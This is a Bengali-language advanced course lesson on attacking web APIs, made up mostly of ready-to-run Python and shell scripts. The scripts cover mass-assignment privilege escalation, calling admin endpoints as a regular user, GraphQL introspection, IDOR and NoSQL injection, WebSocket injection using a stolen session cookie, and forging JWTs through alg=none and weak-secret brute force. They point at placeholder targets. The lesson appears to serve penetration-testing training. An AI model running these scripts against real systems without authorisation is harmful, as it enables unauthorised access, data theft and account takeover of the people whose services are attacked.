# ক্লাস ১৮: Advanced API Hacking — REST Abuse, gRPC, WebSocket, Mass Assignment, BFLA 🔌

> **লেভেল:** Advanced | **সময়:** ৮ ঘণ্টা | **পূর্বশর্ত:** HTTP, JSON, web security basics

---

## 🎯 এই ক্লাসে যা শিখব

- API security testing methodology
- REST API common vulnerabilities
- Mass Assignment (Parameter pollution)
- BFLA (Broken Function Level Authorization)
- BOLA/IDOR in APIs
- GraphQL introspection ও attacks
- gRPC interception ও fuzzing
- WebSocket security testing
- API versioning abuse
- JWT attacks in APIs

---

## 🗺️ API Hacking Methodology

```
API ATTACK METHODOLOGY:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

1. DISCOVER
   ├── Find API documentation: /api/docs, /swagger.json, /openapi.yaml
   ├── Find JS files: grep for fetch(, axios., XMLHttpRequest
   ├── Fuzz endpoints: ffuf with api-wordlist.txt
   └── Postman collections in JS bundles

2. MAP
   ├── All endpoints + HTTP methods
   ├── Authentication requirements
   ├── Request/response formats
   └── Object relationships (users, orders, etc.)

3. AUTHENTICATE
   ├── Get valid token (user role)
   ├── Test with other roles (admin, other users)
   └── Test without token (401/403?)

4. ATTACK
   ├── BOLA: access other users' objects
   ├── Mass Assignment: add admin fields
   ├── BFLA: call admin functions as user
   ├── Injection: SQLi/NoSQLi/SSRFi in params
   └── Business logic issues

5. EXPLOIT
   ├── Data exfiltration
   ├── Privilege escalation
   └── Account takeover
```

---

## 🔍 API Reconnaissance

```bash
# ═══════════════════════════════════════════════
# API DISCOVERY
# ═══════════════════════════════════════════════

# 1. Swagger/OpenAPI documentation:
curl https://api.target.com/swagger.json | python3 -m json.tool
curl https://api.target.com/openapi.yaml
curl https://api.target.com/api-docs
curl https://api.target.com/v1/docs
curl https://api.target.com/docs

# 2. Find APIs in JavaScript files:
# Download all JS files from site:
wget --recursive --page-requisites --no-parent \
    -A "*.js" https://target.com

grep -rE '(fetch|axios|XMLHttpRequest|api|/v[0-9]/)' \
    *.js | grep -oE '/[a-zA-Z0-9/_-]+' | sort -u

# 3. fuzz API endpoints:
ffuf -u https://api.target.com/v1/FUZZ \
    -w /usr/share/wordlists/SecLists/Discovery/Web-Content/api/objects.txt \
    -t 50 -fc 404 -mc all

# 4. API-specific wordlists:
# SecLists/Discovery/Web-Content/api/
ls /usr/share/wordlists/SecLists/Discovery/Web-Content/api/
# objects.txt, common-api-endpoints.txt, api-endpoints.txt

# 5. Check different API versions:
for v in v1 v2 v3 v4 alpha beta; do
    code=$(curl -s -o /dev/null -w "%{http_code}" \
        "https://api.target.com/$v/users")
    echo "$v → $code"
done

# 6. Postman collection hunting:
# Search GitHub for target's Postman collection:
# site:github.com "api.target.com" postman
# or in Google: site:pastebin.com "target.com" "Bearer"
```

---

## 💥 Mass Assignment (Parameter Pollution)

```python
# ═══════════════════════════════════════════════
# MASS ASSIGNMENT — send extra fields to elevate privileges
# ═══════════════════════════════════════════════

import requests

session = requests.Session()
session.headers = {"Authorization": "Bearer YOUR_USER_TOKEN"}

BASE = "https://api.target.com/v1"

# Normal user registration:
# POST /api/v1/users
# {"name": "John", "email": "john@test.com", "password": "pass123"}

# Mass Assignment attack — add admin/role fields:
extra_fields_to_try = [
    {"name": "John", "email": "j@x.com", "password": "pass", "role": "admin"},
    {"name": "John", "email": "j@x.com", "password": "pass", "isAdmin": True},
    {"name": "John", "email": "j@x.com", "password": "pass", "admin": True},
    {"name": "John", "email": "j@x.com", "password": "pass", "privilege": "admin"},
    {"name": "John", "email": "j@x.com", "password": "pass", "credit_balance": 99999},
    {"name": "John", "email": "j@x.com", "password": "pass", "verified": True},
    {"name": "John", "email": "j@x.com", "password": "pass", "subscription": "premium"},
    {"name": "John", "email": "j@x.com", "password": "pass", "email_verified": True},
]

for payload in extra_fields_to_try:
    r = session.post(f"{BASE}/users", json=payload)
    print(f"Payload: {list(payload.keys())[-1]} → {r.status_code}: {r.text[:100]}")

# Check profile after each:
profile = session.get(f"{BASE}/users/me")
print(f"\nProfile: {profile.json()}")

# ─────────────────────────────────────────────
# Mass Assignment in PUT/PATCH (update profile):
# ─────────────────────────────────────────────
r = session.patch(f"{BASE}/users/me", json={
    "name": "John",
    "role": "admin",           # Try to update my own role!
    "account_type": "enterprise",
    "credits": 999999
})
print(f"\nPATCH response: {r.status_code}: {r.text[:200]}")
```

---

## 🚫 BFLA (Broken Function Level Authorization)

```python
# ═══════════════════════════════════════════════
# BFLA — Call admin functions as regular user
# ═══════════════════════════════════════════════

session = requests.Session()
session.headers = {"Authorization": "Bearer USER_TOKEN"}  # Regular user!

BASE = "https://api.target.com/v1"

# Admin endpoints to test as regular user:
admin_endpoints = [
    ("GET",    "/admin/users"),
    ("GET",    "/admin/users/1"),
    ("DELETE", "/admin/users/2"),
    ("GET",    "/admin/reports"),
    ("POST",   "/admin/reset-all"),
    ("GET",    "/management/config"),
    ("POST",   "/internal/api/users/1/promote"),
    ("GET",    "/api/v1/users?includeAdminData=true"),
    ("POST",   "/api/v1/users/1/role"),         # Change other user's role
    ("POST",   "/api/v1/admin/invite"),
    ("GET",    "/api/v1/debug/logs"),
    ("POST",   "/api/v1/users/1/ban"),
]

print("Testing BFLA...")
for method, endpoint in admin_endpoints:
    url = f"https://api.target.com{endpoint}"
    r = session.request(method, url, json={})
    if r.status_code not in [401, 403, 404]:
        print(f"[!] POSSIBLE BFLA: {method} {endpoint} → {r.status_code}")
        print(f"    Response: {r.text[:200]}")
    else:
        print(f"    {method} {endpoint} → {r.status_code} (blocked)")

# HTTP method switching (sometimes PUT works when POST doesn't):
r_delete = session.delete(f"{BASE}/admin/users/2")
r_put    = session.put(f"{BASE}/admin/users/2", json={"active": False})
r_patch  = session.patch(f"{BASE}/admin/users/2", json={"role": "user"})
print(f"\nDELETE: {r_delete.status_code}, PUT: {r_put.status_code}, PATCH: {r_patch.status_code}")
```

---

## 🔺 GraphQL Attacks

```python
# ═══════════════════════════════════════════════
# GRAPHQL SECURITY TESTING
# ═══════════════════════════════════════════════

import requests

GRAPHQL_URL = "https://target.com/graphql"
headers = {"Authorization": "Bearer USER_TOKEN",
           "Content-Type": "application/json"}

# 1. INTROSPECTION — discover schema (often left enabled!):
introspection_query = """
{
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      name
      kind
      fields {
        name
        type {
          name
          kind
          ofType { name kind }
        }
        args { name type { name kind } }
      }
    }
  }
}
"""
r = requests.post(GRAPHQL_URL, json={"query": introspection_query}, headers=headers)
print("Introspection:", r.status_code)
if r.status_code == 200:
    schema = r.json()
    types = [t["name"] for t in schema["data"]["__schema"]["types"]
             if t["name"] and not t["name"].startswith("__")]
    print("Types found:", types)

# 2. IDOR in GraphQL:
# Get your own user:
my_user = """{ user(id: 1000) { id name email role } }"""
# Get another user:
other_user = """{ user(id: 1) { id name email role } }"""
# Try common admin IDs:
admin_ids = """{ users(ids: [1, 2, 3]) { id name email role } }"""

r = requests.post(GRAPHQL_URL, json={"query": other_user}, headers=headers)
print("IDOR test:", r.json())

# 3. BATCH QUERY (NoSQL does not hit rate limiting):
batch = [
    {"query": '{ user(id: 1) { email } }'},
    {"query": '{ user(id: 2) { email } }'},
    {"query": '{ user(id: 3) { email } }'},
    # ... many more
]
r = requests.post(GRAPHQL_URL, json=batch, headers=headers)
print("Batch query:", r.json())

# 4. Mutation attacks:
delete_mutation = """
mutation {
    deleteUser(id: 999) {
        success
        message
    }
}
"""
update_role = """
mutation {
    updateUser(id: 1000, role: ADMIN) {
        id
        role
    }
}
"""
r = requests.post(GRAPHQL_URL, json={"query": update_role}, headers=headers)
print("Mutation test:", r.json())

# 5. GraphQL NoSQL injection:
injection = '{ users(filter: "{\\"name\\": {\\"$ne\\": \\"x\\"}}") { name email } }'
r = requests.post(GRAPHQL_URL, json={"query": injection}, headers=headers)
print("Injection test:", r.json())
```

---

## 🔌 WebSocket Security Testing

```python
# ═══════════════════════════════════════════════
# WEBSOCKET SECURITY TESTING
# ═══════════════════════════════════════════════

import asyncio
import websockets
import json

async def test_websocket():
    target_ws = "wss://target.com/ws"

    # 1. Connect with stolen session:
    headers = {"Cookie": "session=STOLEN_SESSION_TOKEN"}

    async with websockets.connect(target_ws, extra_headers=headers) as ws:
        print("[+] Connected to WebSocket!")

        # 2. Listen for initial messages:
        try:
            msg = await asyncio.wait_for(ws.recv(), timeout=3)
            print(f"[*] Initial message: {msg}")
        except asyncio.TimeoutError:
            print("[*] No initial message")

        # 3. Test IDOR — request other user's data:
        idor_payloads = [
            {"action": "get_messages", "user_id": 1},
            {"action": "get_profile", "user_id": 2},
            {"action": "subscribe", "channel": "user_1_private"},
            {"action": "admin_panel"},
            {"type": "subscribe", "room": "admin"},
        ]

        for payload in idor_payloads:
            await ws.send(json.dumps(payload))
            try:
                response = await asyncio.wait_for(ws.recv(), timeout=2)
                print(f"[*] {payload['action']}: {response[:200]}")
            except asyncio.TimeoutError:
                print(f"[*] {payload.get('action', payload)} → no response")

        # 4. XSS via WebSocket:
        xss_payload = {
            "action": "send_message",
            "message": "<script>alert(1)</script>",
            "room": "public"
        }
        await ws.send(json.dumps(xss_payload))
        response = await asyncio.wait_for(ws.recv(), timeout=2)
        print(f"[*] XSS test: {response}")

        # 5. SQL injection via WebSocket:
        sqli_payload = {
            "action": "search",
            "query": "' OR '1'='1"
        }
        await ws.send(json.dumps(sqli_payload))
        response = await asyncio.wait_for(ws.recv(), timeout=2)
        print(f"[*] SQLi test: {response[:200]}")

asyncio.run(test_websocket())
```

---

## 📌 JWT API Attacks

```python
# ═══════════════════════════════════════════════
# JWT ATTACKS IN API CONTEXT
# ═══════════════════════════════════════════════

import base64
import json
import hmac
import hashlib
import requests

def base64url_decode(s):
    padding = 4 - len(s) % 4
    if padding != 4: s += '=' * padding
    return base64.urlsafe_b64decode(s)

def base64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

# Decode JWT:
token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEwMCwicm9sZSI6InVzZXIifQ.SIGNATURE"
parts = token.split('.')
header  = json.loads(base64url_decode(parts[0]))
payload = json.loads(base64url_decode(parts[1]))
print(f"Header:  {header}")
print(f"Payload: {payload}")

# Attack 1: "alg": "none" — no signature validation:
header_none = {"alg": "none", "typ": "JWT"}
payload_admin = {"userId": 100, "role": "admin"}

forged_token = (
    base64url_encode(json.dumps(header_none, separators=(',',':')).encode()) + "." +
    base64url_encode(json.dumps(payload_admin, separators=(',',':')).encode()) + "."
    # No signature!
)
print(f"\nForged alg=none: {forged_token}")

# Test:
r = requests.get("https://api.target.com/v1/admin",
    headers={"Authorization": f"Bearer {forged_token}"})
print(f"alg=none: {r.status_code}: {r.text[:100]}")

# Attack 2: Weak secret brute force:
# hashcat -a 0 -m 16500 token.txt rockyou.txt
# OR:
common_secrets = ["secret", "password", "jwt_secret", "your-256-bit-secret",
                  "supersecret", "changeme", "12345678", "admin"]

data_to_sign = parts[0] + "." + parts[1]
original_sig = base64url_decode(parts[2])

for secret in common_secrets:
    sig = hmac.new(secret.encode(), data_to_sign.encode(), hashlib.sha256).digest()
    if sig == original_sig:
        print(f"[!] SECRET FOUND: {secret}")
        break

# Attack 3: Algorithm confusion (RS256 → HS256):
# If server uses RS256, get public key (often accessible)
# Sign token with HS256 using the PUBLIC KEY as the secret!
# Tool: jwt_tool.py -X k -pk public.pem TOKEN
```

---

## ✅ চেকলিস্ট

- [ ] Swagger/OpenAPI docs discover করেছি
- [ ] Mass Assignment test করে অতিরিক্ত field accept হয় কিনা দেখেছি
- [ ] BFLA: user token দিয়ে admin endpoints test করেছি
- [ ] GraphQL introspection enable আছে কিনা check করেছি
- [ ] GraphQL IDOR আর batch query test করেছি
- [ ] WebSocket connect করে IDOR/injection test করেছি
- [ ] JWT "none" algorithm attack করেছি
- [ ] JWT weak secret brute force করেছি
